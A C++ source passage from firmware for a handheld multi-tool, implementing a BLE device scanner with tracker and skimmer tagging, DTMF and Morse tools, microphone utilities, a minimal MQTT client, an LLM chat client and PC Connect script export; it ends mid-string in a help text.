// A live, deduped BLE device list on the shared unified view. Each row is
// auto-classified (Flipper / AirTag / Tile / … via device_classify) and the
// detector modes badge their matches so the list reads like Recon.
screen::WardriveScreen::WorkerFn ble_wall_worker(BleMode mode) {
    return [mode](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
                  const screen::WardriveScreen::StatusFn& status) {
        const int window =
            (mode == BleMode::Flipper || mode == BleMode::Airtag || mode == BleMode::Skimmer) ? 8 : 4;
        struct Seen {
            int rssi{-127};
            int best{-127};
            int hits{0};
            screen::WardriveRow row;
        };
        std::map<std::string, Seen> seen;
        int scans = 0;
        bool ever = false;
        auto shown = [](const std::string& s) { return s.empty() ? std::string("\xE2\x80\x94") : s; };
        status(N_("scanning..."));
        while (!cancel) {
            std::vector<platform::BleDevice> devs;
            std::string err;
            if (!platform::ble_scan_once(devs, err, window, cancel_ptr(cancel))) {
                if (cancel) break;
                status("BLE: " + err);
                if (!ever) return;
                sleep_cancel(cancel, 2000);
                continue;
            }
            ever = true;
            ++scans;
            for (const auto& d : devs) {
                if (d.address.empty()) continue;
                std::string mtag;
                if (!ble_matches(mode, d, mtag)) continue;
                Seen& s = seen[d.address];
                const bool is_new = s.hits == 0;
                ++s.hits;
                s.rssi = d.rssi;
                if (is_new || d.rssi > s.best) s.best = d.rssi;
                const auto cls = platform::classify_ble(d);
                std::string badge;
                if (mode == BleMode::Flipper) badge = "FLIPPER";
                else if (mode == BleMode::Airtag) badge = "AIRTAG";
                else if (mode == BleMode::Skimmer) badge = "SKIMMER";
                else badge = cls.tag;  // Scan / Drone ID — full auto-classification

                const std::string clean_name = (d.name.empty() || d.name == "(unknown)") ? std::string() : d.name;
                screen::WardriveRow row;
                row.key = d.address;
                row.name = clean_name.empty() ? d.address : clean_name;
                row.mac = d.address;
                row.vendor = cls.vendor;
                row.confidence = std::to_string(cls.confidence) + "%";
                row.channel = "-";
                row.rssi = std::to_string(d.rssi);
                row.mark = badge;
                row.radio = "ble";
                row.details = {
                    {N_("Type"), cls.label},
                    {N_("Device"), badge},
                    {"MAC", d.address},
                    {N_("Vendor"), shown(cls.vendor)},
                    {N_("Confidence"), row.confidence},
                    {N_("Name"), clean_name.empty() ? std::string(N_("(no name)")) : clean_name},
                    {N_("Address"), d.address},
                    {"RSSI", sfmt("%d dBm", d.rssi)},
                    {N_("Est. distance"), est_distance_str(d.rssi)},
                    {N_("Services"), shown(d.services)},
                    {N_("Mfg"), shown(d.mfg_hex)},
                    {N_("Seen"), std::to_string(s.hits)},
                };
                // AirTag / Find My: surface battery, state and key right under Type.
                if (mode == BleMode::Airtag) {
                    FindMyInfo info;
                    if (parse_find_my_device(d, info)) {
                        std::vector<std::pair<std::string, std::string>> extra = {
                            {N_("State"), info.separated ? N_("separated (lost mode)") : N_("with owner / near")},
                            {N_("Battery"), find_my_battery_label(info.battery)},
                        };
                        if (!info.key_prefix.empty()) extra.push_back({N_("Key"), info.key_prefix});
                        row.details.insert(row.details.begin() + 1, extra.begin(), extra.end());
                    }
                } else if (!mtag.empty()) {
                    row.details.insert(row.details.begin() + 1, {N_("Match"), mtag});
                }
                s.row = std::move(row);
            }

            std::vector<const Seen*> order;
            for (const auto& kv : seen) order.push_back(&kv.second);
            std::sort(order.begin(), order.end(), [](const Seen* a, const Seen* b) {
                if (a->rssi != b->rssi) return a->rssi > b->rssi;
                return a->row.name < b->row.name;
            });
            std::vector<screen::WardriveRow> rows;
            for (const Seen* s : order) {
                rows.push_back(s->row);
                if (rows.size() >= 150) break;
            }
            set_rows(std::move(rows));
            status(sfmt(trn("%zu device", "%zu devices", seen.size()), seen.size()) + "  " + sfmt(trn("%d scan", "%d scans", scans), scans));
            if (!sleep_cancel(cancel, 200)) break;
        }
    };
}

Screen make_ble_wall(VM& vm, AssetManager& assets, ToolId id, const std::string& param, BleMode mode,
                     const char* title, const char* slug) {
    if (!platform::net_helpers_ready()) return ask_net_caps(vm, assets, id, param);
    if (Screen need = require_ble_radio(vm, assets, id, param); need) return need;
    auto s = std::make_unique<screen::WardriveScreen>(vm, assets, tr(title), N_("Device"), ble_wall_worker(mode));
    s->set_save_slug(slug);
    s->set_show_channel(false);  // BLE has no Wi-Fi channel
    return s;
}

Screen make_ble_disconnect(VM& vm, AssetManager& assets) {
    std::string err;
    const bool ok = platform::ble_power_off(err);
    screen::InfoScreen::Fields fields = {{N_("result"), ok ? tr("Bluetooth powered off") : "Could not power off"}};
    if (!err.empty()) fields.push_back({N_("note"), err});
    return make_info_card(vm, assets, tr("BLE Disconnect"), std::move(fields), ok ? "OK" : "error",
                          ok ? view::StatusPillKind::Ok : view::StatusPillKind::Error);
}

// ---------------------------------------------------------------------------------------------
// DTMF / Morse / Microphone
// ---------------------------------------------------------------------------------------------

constexpr float kDtmfRows[4] = {697, 770, 852, 941};
constexpr float kDtmfCols[4] = {1209, 1336, 1477, 1633};
constexpr char kDtmfLayout[4][4] = {{'1', '2', '3', 'A'}, {'4', '5', '6', 'B'}, {'7', '8', '9', 'C'}, {'*', '0', '#', 'D'}};

Worker dtmf_listen_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        constexpr int kRate = 8000;
        status(N_("listening..."));
        char last = 0;
        std::string decoded;
        while (!cancel) {
            std::vector<int16_t> pcm;
            std::string err;
            if (!platform::capture_pcm(pcm, kRate, 120, err, cancel_ptr(cancel))) {
                if (!cancel) log("capture: " + err);
                return;
            }
            if (pcm.size() < 200) continue;
            const double e = energy_of(pcm);
            const double n = static_cast<double>(pcm.size());
            char found = 0;
            if (std::sqrt(e / n) > 300.0) {
                double rp[4];
                double cp[4];
                int rb = 0;
                int cb = 0;
                for (int i = 0; i < 4; ++i) {
                    rp[i] = goertzel_power(pcm.data(), pcm.size(), kDtmfRows[i], kRate);
                    cp[i] = goertzel_power(pcm.data(), pcm.size(), kDtmfCols[i], kRate);
                    if (rp[i] > rp[rb]) rb = i;
                    if (cp[i] > cp[cb]) cb = i;
                }
                const double norm = n * e;
                auto second = [](const double* p, int best) {
                    double s = 0;
                    for (int i = 0; i < 4; ++i) {
                        if (i != best) s = std::max(s, p[i]);
                    }
                    return s;
                };
                if (rp[rb] / norm > 0.1 && cp[cb] / norm > 0.1 && second(rp, rb) < 0.3 * rp[rb] && second(cp, cb) < 0.3 * cp[cb]) {
                    found = kDtmfLayout[rb][cb];
                }
            }
            if (found && found != last) {
                decoded.push_back(found);
                log(sfmt("key %c   seq: %s", found, decoded.c_str()));
                status(sfmt(tr("decoded %c"), found));
            }
            last = found;
        }
    };
}

Screen make_dtmf(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::Dtmf;
    if (st.name == "listen") return make_run(vm, assets, tr("Tone Listen"), dtmf_listen_worker());
    if (st.name == "dialer") return std::make_unique<screen::DtmfDialerScreen>(vm, assets);
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Tone Dialer"), "dialer"));
    e.push_back(stage_entry(vm, id, tr("Listen"), "listen"));
    return make_options(vm, assets, tr("Tone Dialer"), std::move(e));
}

Screen make_text2sam(VM& vm, AssetManager& assets) {
    return std::make_unique<screen::SamScreen>(vm, assets);
}

const char* morse_code(char c) {
    static const char* kLetters[26] = {".-",   "-...", "-.-.", "-..",  ".",   "..-.", "--.",  "....", "..",
                                       ".---", "-.-",  ".-..", "--",   "-.",  "---",  ".--.", "--.-", ".-.",
                                       "...",  "-",    "..-",  "...-", ".--", "-..-", "-.--", "--.."};
    static const char* kDigits[10] = {"-----", ".----", "..---", "...--", "....-", ".....", "-....", "--...", "---..", "----."};
    if (c >= 'a' && c <= 'z') c = static_cast<char>(c - 'a' + 'A');
    if (c >= 'A' && c <= 'Z') return kLetters[c - 'A'];
    if (c >= '0' && c <= '9') return kDigits[c - '0'];
    return nullptr;
}

char morse_decode(const std::string& code) {
    for (char c = 'A'; c <= 'Z'; ++c) {
        if (code == morse_code(c)) return c;
    }
    for (char c = '0'; c <= '9'; ++c) {
        if (code == morse_code(c)) return c;
    }
    return '?';
}

int morse_wpm() {
    const int v = std::atoi(read_config_value("morse_wpm.txt", "15").c_str());
    return std::max(5, std::min(40, v == 0 ? 15 : v));
}

Worker morse_play_worker(std::string text, bool raw_symbols) {
    return [text, raw_symbols](Cancel& cancel, const Log& log, const Status& status) {
        const int unit = 1200 / morse_wpm();
        constexpr float kFreq = 700.0f;
        std::string err;
        auto play_symbols = [&](const std::string& sym) {
            for (char s : sym) {
                if (cancel) return false;
                if (s == '.' || s == '-') {
                    if (!platform::play_tone(kFreq, s == '.' ? unit : unit * 3, err)) {
                        log("audio: " + err);
                        return false;
                    }
                    if (!sleep_cancel(cancel, unit)) return false;
                }
            }
            return true;
        };
        if (raw_symbols) {
            log(text);
            status(sfmt("%d WPM", morse_wpm()));
            play_symbols(text);
            return;
        }
        status(sfmt("%d WPM", morse_wpm()));
        for (char c : text) {
            if (cancel) return;
            if (c == ' ') {
                log("/");
                if (!sleep_cancel(cancel, unit * 4)) return;
                continue;
            }
            const char* code = morse_code(c);
            if (!code) continue;
            log(sfmt("%c  %s", std::toupper(static_cast<unsigned char>(c)), code));
            if (!play_symbols(code)) return;
            if (!sleep_cancel(cancel, unit * 2)) return;
        }
        log("done");
    };
}

Worker morse_mic_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        constexpr int kRate = 8000;
        constexpr int kWin = 80; // 10 ms
        const int unit_ms = 1200 / morse_wpm();
        status(N_("listening 8s for ~700 Hz tone..."));
        std::vector<int16_t> pcm;
        std::string err;
        if (!platform::capture_pcm(pcm, kRate, 8000, err, cancel_ptr(cancel))) {
            log("capture: " + err);
            return;
        }
        std::vector<double> pw;
        double mx = 0;
        for (size_t i = 0; i + kWin <= pcm.size(); i += kWin) {
            pw.push_back(goertzel_power(pcm.data() + i, kWin, 700.0, kRate));
            mx = std::max(mx, pw.back());
        }
        if (pw.empty() || mx < 1e9) {
            log("no tone detected");
            return;
        }
        std::string text;
        std::string symbol;
        int run = 0;
        bool on = false;
        auto flush_on = [&](int ms) { symbol.push_back(ms < unit_ms * 2 ? '.' : '-'); };
        auto flush_off = [&](int ms) {
            if (ms >= unit_ms * 2 && !symbol.empty()) {
                text.push_back(morse_decode(symbol));
                symbol.clear();
                if (ms >= unit_ms * 5) text.push_back(' ');
            }
        };
        for (double p : pw) {
            const bool now = p > 0.3 * mx;
            if (now == on) {
                ++run;
                continue;
            }
            if (run > 0) {
                if (on) flush_on(run * 10);
                else flush_off(run * 10);
            }
            on = now;
            run = 1;
        }
        if (on && run > 0) flush_on(run * 10);
        if (!symbol.empty()) text.push_back(morse_decode(symbol));
        log("decoded: " + (text.empty() ? std::string("(nothing)") : text));
    };
}

Screen make_morse(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::Morse;
    if (st.name == "ask_text") return ask_then(vm, assets, id, tr("Morse Text"), tr("text to send"), "", "text");
    if (st.name == "ask_key") return ask_then(vm, assets, id, tr("Morse Key"), tr("dots and dashes, e.g. .- -..."), "", "key");
    if (st.name == "text") return make_run(vm, assets, tr("Morse Send"), morse_play_worker(st.arg, false));
    if (st.name == "key") return make_run(vm, assets, tr("Morse Key"), morse_play_worker(st.arg, true));
    if (st.name == "mic") return make_run(vm, assets, tr("Morse Mic"), morse_mic_worker());
    if (st.name == "letters") {
        std::vector<std::string> lines;
        for (char c = 'A'; c <= 'Z'; ++c) lines.push_back(sfmt("%c  %s", c, morse_code(c)));
        for (char c = '0'; c <= '9'; ++c) lines.push_back(sfmt("%c  %s", c, morse_code(c)));
        return make_results(vm, assets, tr("Morse Letters"), std::move(lines));
    }
    if (st.name == "ask_speed") {
        return make_prompt(vm, assets, tr("Morse Speed"), tr("words per minute (5-40)"), std::to_string(morse_wpm()),
                           [&vm, id](const std::string& v) {
                               const int w = std::max(5, std::min(40, std::atoi(trim(v).c_str())));
                               write_text_file(tools::config_file("morse_wpm.txt"), std::to_string(w) + "\n");
                               nav(vm, id, "");
                           });
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Text"), "ask_text"));
    e.push_back(stage_entry(vm, id, tr("Key (dots/dashes)"), "ask_key"));
    e.push_back(stage_entry(vm, id, tr("Letters"), "letters"));
    e.push_back(stage_entry(vm, id, sfmt(tr("Speed (%d WPM)"), morse_wpm()), "ask_speed"));
    e.push_back(stage_entry(vm, id, tr("Mic (decode)"), "mic"));
    return make_options(vm, assets, tr("Morse"), std::move(e));
}

Worker mic_spectrum_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        constexpr int kRate = 8000;
        static const double kBands[] = {250, 500, 1000, 1500, 2000, 2500, 3000, 3500};
        while (!cancel) {
            std::vector<int16_t> pcm;
            std::string err;
            if (!platform::capture_pcm(pcm, kRate, 250, err, cancel_ptr(cancel))) {
                if (!cancel) log("capture: " + err);
                return;
            }
            if (pcm.empty()) continue;
            const double n = static_cast<double>(pcm.size());
            const double rms = std::sqrt(energy_of(pcm) / n);
            status(sfmt("rms %.0f", rms));
            // Two compact rows of four bands per capture keeps the small display readable.
            std::string row;
            int idx = 0;
            for (double f : kBands) {
                const double amp = 2.0 * std::sqrt(std::max(0.0, goertzel_power(pcm.data(), pcm.size(), f, kRate))) / n;
                const int bars = static_cast<int>(std::min(12.0, std::log10(1.0 + amp) * 3.0));
                row += sfmt("%.0f:", f) + std::string(static_cast<size_t>(bars), '|') + " ";
                if (++idx % 4 == 0) {
                    log(row);
                    row.clear();
                }
            }
        }
    };
}

std::string newest_recording() {
    const fs::path dir = fs::path(tools::data_dir("mic"));
    std::string best;
    std::error_code ec;
    for (const auto& de : fs::directory_iterator(dir, ec)) {
        if (de.path().extension() != ".wav") continue;
        const std::string p = de.path().string();
        if (best.empty() || p > best) best = p;
    }
    return best;
}

Worker mic_record_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        constexpr int kRate = 16000;
        status(N_("recording 5s..."));
        std::vector<int16_t> pcm;
        std::string err;
        if (!platform::capture_pcm(pcm, kRate, 5000, err, cancel_ptr(cancel))) {
            log("capture: " + err);
            return;
        }
        const std::string dir = ensure_subdir("mic");
        const std::string path = dir + "/rec-" + timestamp_name() + ".wav";
        if (!platform::write_wav(path, pcm, kRate, err)) {
            log("write failed: " + err);
            return;
        }
        log("saved " + path);
    };
}

Worker mic_play_worker() {
    return [](Cancel&, const Log& log, const Status& status) {
        const std::string path = newest_recording();
        if (path.empty()) {
            log("no recordings yet");
            return;
        }
        status(N_("playing"));
        log(path);
        std::string err;
        if (!platform::play_wav(path, err)) log("play failed: " + err);
    };
}

Screen make_microphone(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::Microphone;
    if (st.name == "spectrum") return make_run(vm, assets, tr("Mic Spectrum"), mic_spectrum_worker());
    if (st.name == "record") return make_run(vm, assets, tr("Mic Record"), mic_record_worker());
    if (st.name == "play") return make_run(vm, assets, tr("Mic Play"), mic_play_worker());
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Spectrum"), "spectrum"));
    e.push_back(stage_entry(vm, id, tr("Record (5s)"), "record"));
    e.push_back(stage_entry(vm, id, tr("Play last"), "play"));
    return make_options(vm, assets, tr("Microphone"), std::move(e));
}

// ---------------------------------------------------------------------------------------------
// MQTT 3.1.1 (minimal)
// ---------------------------------------------------------------------------------------------

struct MqttState {
    std::mutex mu;
    int fd = -1;
    std::string broker;
};

MqttState& mqtt_state() {
    static MqttState s;
    return s;
}

int mqtt_fd() {
    auto& s = mqtt_state();
    std::lock_guard<std::mutex> lock(s.mu);
    return s.fd;
}

std::string mqtt_broker() {
    auto& s = mqtt_state();
    std::lock_guard<std::mutex> lock(s.mu);
    return s.broker;
}

void mqtt_drop(int fd) {
    auto& s = mqtt_state();
    std::lock_guard<std::mutex> lock(s.mu);
    if (s.fd == fd && fd >= 0) {
        ::close(fd);
        s.fd = -1;
        s.broker.clear();
    }
}

void mqtt_put_str(std::string& out, const std::string& s) {
    out.push_back(static_cast<char>((s.size() >> 8) & 0xFF));
    out.push_back(static_cast<char>(s.size() & 0xFF));
    out += s;
}

bool mqtt_send(int fd, uint8_t header, const std::string& payload) {
    std::string pkt;
    pkt.push_back(static_cast<char>(header));
    size_t len = payload.size();
    do {
        uint8_t b = len % 128;
        len /= 128;
        if (len > 0) b |= 0x80;
        pkt.push_back(static_cast<char>(b));
    } while (len > 0);
    pkt += payload;
    return send_all(fd, pkt);
}

// 1 = packet read, 0 = nothing (timeout/cancel), -1 = closed or malformed.
int mqtt_read(int fd, Cancel& cancel, int wait_ms, uint8_t& header, std::string& payload) {
    const int r = read_exact(fd, &header, 1, cancel, wait_ms);
    if (r != 1) return r;
    size_t len = 0;
    size_t mult = 1;
    for (int i = 0; i < 4; ++i) {
        uint8_t b = 0;
        if (read_exact(fd, &b, 1, cancel, 3000) != 1) return -1;
        len += (b & 0x7F) * mult;
        mult *= 128;
        if (!(b & 0x80)) break;
    }
    if (len > 65536) return -1;
    payload.assign(len, '\0');
    if (len > 0 && read_exact(fd, reinterpret_cast<uint8_t*>(&payload[0]), len, cancel, 5000) != 1) return -1;
    return 1;
}

Worker mqtt_connect_worker(std::string arg) {
    return [arg](Cancel& cancel, const Log& log, const Status& status) {
        std::string host;
        uint16_t port = 0;
        if (!split_host_port(arg, host, port, 1883)) {
            log("usage: host[:port]");
            return;
        }
        mqtt_drop(mqtt_fd());
        status(sfmt(tr("connecting %s:%u"), host.c_str(), port));
        std::string err;
        int fd = connect_tcp(host, port, 5000, cancel, err);
        if (fd < 0) {
            log("connect failed: " + err);
            return;
        }
        std::string p;
        mqtt_put_str(p, "MQTT");
        p.push_back(4);    // level 3.1.1
        p.push_back(0x02); // clean session
        p.push_back(0);    // keepalive 0 = disabled
        p.push_back(0);
        mqtt_put_str(p, sfmt("kvxzero-%04x", static_cast<unsigned>(std::time(nullptr) & 0xFFFF)));
        if (!mqtt_send(fd, 0x10, p)) {
            log("send failed");
            ::close(fd);
            return;
        }
        uint8_t ack[4];
        if (read_exact(fd, ack, 4, cancel, 5000) != 1 || ack[0] != 0x20) {
            log("no CONNACK");
            ::close(fd);
            return;
        }
        if (ack[3] != 0) {
            log(sfmt("broker refused (code %u)", ack[3]));
            ::close(fd);
            return;
        }
        {
            auto& s = mqtt_state();
            std::lock_guard<std::mutex> lock(s.mu);
            s.fd = fd;
            s.broker = sfmt("%s:%u", host.c_str(), port);
        }
        log(sfmt("connected to %s:%u", host.c_str(), port));
        status("connected");
    };
}

Worker mqtt_sub_worker(std::string topic) {
    return [topic](Cancel& cancel, const Log& log, const Status& status) {
        const int fd = mqtt_fd();
        if (fd < 0) {
            log("not connected; use Connect first");
            return;
        }
        std::string p;
        p.push_back(0);
        p.push_back(1);
        mqtt_put_str(p, topic);
        p.push_back(0); // QoS 0
        if (!mqtt_send(fd, 0x82, p)) {
            log("send failed");
            mqtt_drop(fd);
            return;
        }
        log("subscribing " + topic);
        status(sfmt(tr("topic: %s"), topic.c_str()));
        while (!cancel) {
            uint8_t hdr = 0;
            std::string pl;
            const int r = mqtt_read(fd, cancel, 200, hdr, pl);
            if (r < 0) {
                log("connection closed");
                mqtt_drop(fd);
                return;
            }
            if (r == 0) continue;
            const int type = hdr >> 4;
            if (type == 9) {
                log("subscribed");
            } else if (type == 3 && pl.size() >= 2) {
                const size_t tl = (static_cast<uint8_t>(pl[0]) << 8) | static_cast<uint8_t>(pl[1]);
                if (pl.size() < 2 + tl) continue;
                const std::string t = pl.substr(2, tl);
                size_t off = 2 + tl;
                const int qos = (hdr >> 1) & 3;
                if (qos > 0 && pl.size() >= off + 2) {
                    std::string ackp = pl.substr(off, 2);
                    off += 2;
                    if (qos == 1) mqtt_send(fd, 0x40, ackp);
                }
                log(shorten(printable(t), 24) + ": " + printable(pl.substr(off)));
            }
        }
    };
}

Worker mqtt_pub_worker(std::string arg) {
    return [arg](Cancel&, const Log& log, const Status&) {
        const int fd = mqtt_fd();
        if (fd < 0) {
            log("not connected; use Connect first");
            return;
        }
        const std::string t = trim(arg);
        const auto sp = t.find(' ');
        const std::string topic = sp == std::string::npos ? t : t.substr(0, sp);
        const std::string msg = sp == std::string::npos ? "" : trim(t.substr(sp + 1));
        if (topic.empty()) {
            log("usage: topic message");
            return;
        }
        std::string p;
        mqtt_put_str(p, topic);
        p += msg;
        if (!mqtt_send(fd, 0x30, p)) {
            log("send failed");
            mqtt_drop(fd);
            return;
        }
        log("published to " + topic);
    };
}

Screen make_mqtt(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::Mqtt;
    if (st.name == "help") {
        return make_info(vm, assets, tr("MQTT help"),
                         tr("Minimal MQTT 3.1.1, QoS 0, no TLS/auth.\n\n"
                         "# Connect\n"
                         "host[:port] (default 1883)\n\n"
                         "# Subscribe\n"
                         "topic filter (e.g. # or home/+)\n\n"
                         "# Publish\n"
                         "`topic message`\n\n"
                         "# Notes\n"
                         "- Connection stays open between screens.\n"
                         "- Disconnect closes it."));
    }
    if (st.name == "ask_connect") return ask_then(vm, assets, id, tr("MQTT Connect"), tr("broker host[:port]"), mqtt_broker(), "connect");
    if (st.name == "ask_sub") return ask_then(vm, assets, id, tr("MQTT Subscribe"), tr("topic filter"), "#", "sub");
    if (st.name == "ask_pub") return ask_then(vm, assets, id, tr("MQTT Publish"), tr("topic message"), "", "pub");
    if (st.name == "connect") return make_run(vm, assets, tr("MQTT Connect"), mqtt_connect_worker(st.arg));
    if (st.name == "sub") return make_run(vm, assets, tr("MQTT Sub"), mqtt_sub_worker(st.arg.empty() ? "#" : st.arg));
    if (st.name == "pub") return make_run(vm, assets, tr("MQTT Pub"), mqtt_pub_worker(st.arg));
    if (st.name == "disconnect") {
        const int fd = mqtt_fd();
        if (fd >= 0) {
            mqtt_send(fd, 0xE0, {});
            mqtt_drop(fd);
        }
        return make_info(vm, assets, "MQTT", tr("Disconnected"));
    }
    const std::string b = mqtt_broker();
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Help"), "help"));
    e.push_back(stage_entry(vm, id, tr("Connect"), "ask_connect"));
    e.push_back(stage_entry(vm, id, tr("Subscribe"), "ask_sub"));
    e.push_back(stage_entry(vm, id, tr("Publish"), "ask_pub"));
    e.push_back(stage_entry(vm, id, tr("Disconnect"), "disconnect"));
    const std::string title = "MQTT · " + (b.empty() ? tr("off") : b);
    return make_options(vm, assets, title, std::move(e));
}

// ---------------------------------------------------------------------------------------------
// LLM chat
// ---------------------------------------------------------------------------------------------

std::string json_escape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        switch (c) {
        case '"': out += "\\\""; break;
        case '\\': out += "\\\\"; break;
        case '\n': out += "\\n"; break;
        case '\r': out += "\\r"; break;
        case '\t': out += "\\t"; break;
        default:
            if (c < 0x20) out += sfmt("\\u%04x", c);
            else out.push_back(static_cast<char>(c));
        }
    }
    return out;
}

// Extract the first string value for "key" (no nesting awareness; good enough for LLM replies).
std::string json_extract_string(const std::string& body, const std::string& key) {
    const std::string needle = "\"" + key + "\"";
    size_t pos = body.find(needle);
    if (pos == std::string::npos) return {};
    pos = body.find(':', pos + needle.size());
    if (pos == std::string::npos) return {};
    pos = body.find('"', pos);
    if (pos == std::string::npos) return {};
    std::string out;
    for (size_t i = pos + 1; i < body.size(); ++i) {
        const char c = body[i];
        if (c == '"') return out;
        if (c != '\\' || i + 1 >= body.size()) {
            out.push_back(c);
            continue;
        }
        const char n = body[++i];
        switch (n) {
        case 'n': out.push_back('\n'); break;
        case 't': out.push_back(' '); break;
        case 'r': break;
        case 'u':
            if (i + 4 < body.size()) {
                const long cp = std::strtol(body.substr(i + 1, 4).c_str(), nullptr, 16);
                out.push_back(cp > 0 && cp < 128 ? static_cast<char>(cp) : '?');
                i += 4;
            }
            break;
        default: out.push_back(n);
        }
    }
    return out;
}

Worker llm_chat_worker(std::string prompt) {
    return [prompt](Cancel&, const Log& log, const Status& status) {
        const std::string url = read_config_value("llm_url.txt", "http://127.0.0.1:11434/api/generate");
        const std::string model = read_config_value("llm_model.txt", "llama3.2");
        const bool openai = url.find("/chat/completions") != std::string::npos;
        std::string payload;
        if (openai) {
            payload = "{\"model\":\"" + json_escape(model) + "\",\"stream\":false,\"messages\":[{\"role\":\"user\",\"content\":\"" +
                      json_escape(prompt) + "\"}]}";
        } else {
            payload = "{\"model\":\"" + json_escape(model) + "\",\"stream\":false,\"prompt\":\"" + json_escape(prompt) + "\"}";
        }
        log("> " + prompt);
        status("waiting for " + url + " (<=45s, Esc after reply)");
        const auto r = platform::http_request("POST", url, payload, 45, 65536);
        if (!r.error.empty()) {
            log("error: " + r.error);
            return;
        }
        std::string text = json_extract_string(r.body, openai ? "content" : "response");
        if (text.empty()) text = r.body;
        if (r.status != 200) log(sfmt("HTTP %d", r.status));
        for (const auto& l : split_lines(text)) {
            if (!l.empty()) log(printable(l));
        }
        status("done");
    };
}

Screen make_llm(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::LlmChat;
    if (st.name == "set_url") {
        return make_prompt(vm, assets, tr("LLM URL"), "e.g. http://host:11434/api/generate",
                           read_config_value("llm_url.txt", "http://127.0.0.1:11434/api/generate"),
                           [&vm, id](const std::string& v) {
                               const std::string u = trim(v);
                               if (!u.empty()) write_text_file(tools::config_file("llm_url.txt"), u + "\n");
                               nav(vm, id, "");
                           });
    }
    if (st.name == "set_model") {
        return make_prompt(vm, assets, tr("LLM model"), tr("model name"), read_config_value("llm_model.txt", "llama3.2"),
                           [&vm, id](const std::string& v) {
                               const std::string m = trim(v);
                               if (!m.empty()) write_text_file(tools::config_file("llm_model.txt"), m + "\n");
                               nav(vm, id, "");
                           });
    }
    if (st.name == "ask_chat") return ask_then(vm, assets, id, tr("LLM Chat"), tr("message"), "", "chat");
    if (st.name == "chat") return make_run(vm, assets, tr("LLM Chat"), llm_chat_worker(st.arg));
    if (st.name == "uart") {
        return make_info(vm, assets, tr("UART LLM"),
                         tr("Accessory: UART-attached LLM module.\n\n"
                            "Wire it to the Grove UART, then use Modules > UART Shell to talk to it."));
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Chat"), "ask_chat"));
    e.push_back(stage_entry(vm, id, tr("Settings: URL"), "set_url"));
    e.push_back(stage_entry(vm, id, tr("Settings: Model"), "set_model"));
    e.push_back(stage_entry(vm, id, tr("UART LLM (accessory)"), "uart"));
    return make_options(vm, assets, tr("LLM Chat"), std::move(e));
}

// ---------------------------------------------------------------------------------------------
// Scripts / GPS / Modules
// ---------------------------------------------------------------------------------------------

bool safe_file_name(const std::string& n) {
    return !n.empty() && n.find('/') == std::string::npos && n.find("..") == std::string::npos && n[0] != '.';
}

bool safe_rel_path(const std::string& rel) {
    if (rel.empty() || rel[0] == '/' || rel.find("..") != std::string::npos) return false;
    for (unsigned char c : rel) {
        if (!(std::isalnum(c) || c == '.' || c == '_' || c == '-' || c == '/')) return false;
    }
    return true;
}

fs::path pcconnect_bundle_root(AssetManager& assets) {
    const fs::path py = assets.resolve("pcconnect/pcconnect.py");
    if (py.empty()) return {};
    return py.parent_path();
}

std::string pcconnect_export_dir() {
    return ensure_subdir("pcconnect");
}

std::vector<std::string> list_pcconnect_scripts(const fs::path& root) {
    std::vector<std::string> out;
    if (root.empty() || !fs::exists(root)) return out;
    static const char* kRootFiles[] = {"pcconnect.py", "protocol.py", "requirements.txt", "README.md"};
    for (const char* name : kRootFiles) {
        if (fs::exists(root / name)) out.emplace_back(name);
    }
    std::error_code ec;
    for (const auto& de : fs::directory_iterator(root / "apps", ec)) {
        std::error_code ec2;
        if (!de.is_regular_file(ec2)) continue;
        const std::string n = de.path().filename().string();
        if (n.size() > 3 && n.substr(n.size() - 3) == ".py") out.push_back("apps/" + n);
    }
    std::sort(out.begin(), out.end());
    return out;
}

bool copy_pcconnect_tree(const fs::path& src, const fs::path& dst, std::string& err) {
    std::error_code ec;
    if (src.empty() || !fs::exists(src)) {
        err = "bundled PC Connect scripts not found";
        return false;
    }
    fs::create_directories(dst, ec);
    if (ec) {
        err = ec.message();
        return false;
    }
    for (fs::recursive_directory_iterator it(src, ec), end; it != end; it.increment(ec)) {
        if (ec) {
            err = ec.message();
            return false;
        }
        const fs::path rel = fs::relative(it->path(), src, ec);
        if (ec || rel.empty() || rel.string().find("..") != std::string::npos) continue;
        const fs::path target = dst / rel;
        if (it->is_directory(ec)) {
            fs::create_directories(target, ec);
        } else if (it->is_regular_file(ec)) {
            fs::create_directories(target.parent_path(), ec);
            fs::copy_file(it->path(), target, fs::copy_options::overwrite_existing, ec);
            if (ec) {
                err = "copy failed: " + rel.string() + ": " + ec.message();
                return false;
            }
        }
    }
    return true;
}

Screen make_pcconnect_howto(VM& vm, AssetManager& assets) {
    return make_info(vm, assets, tr("How to use"),
                     view::device_key_hint(tr("PC Connect lets THIS host drive StickS3 and/or Cardputer ADV over USB. "
                     "The devices are module hubs; this Zero (or a Linux PC) is the client.\n"
                     "\n"
                     "# Roles\n"
                     "- Hubs: M5StickS3 and/or Cardputer ADV running kvxputer (full build).\n"
                     "- Host: this Cardputer Zero, HackberryPi, or any Linux PC.\n"
                     "\n"
                     "# Steps\n"
                     "1. Leave each device on the home screen. Plug it into the host with a data cable.\n"
                     "2. Open PC Connect -> Devices. The host sends hello, then pcconnect if needed. "
                     "You do not have to press a button on the device.\n"
                     "3. Pick a tool. If both devices can run it, choose which one. "
                     "Esc stops the active tool.\n"
                     "4. Optional Python: Export the scripts, then `python3 kvxctl.py devices` "
                     "or `python3 pcconnect.py`.\n"
                     "\n"
                     "# Notes\n"
                     "- Devices are identified by hello board + MAC, not ttyACM number.\n"
                     "- Cardputer ADV IR RX needs an external receiver on Grove.\n"
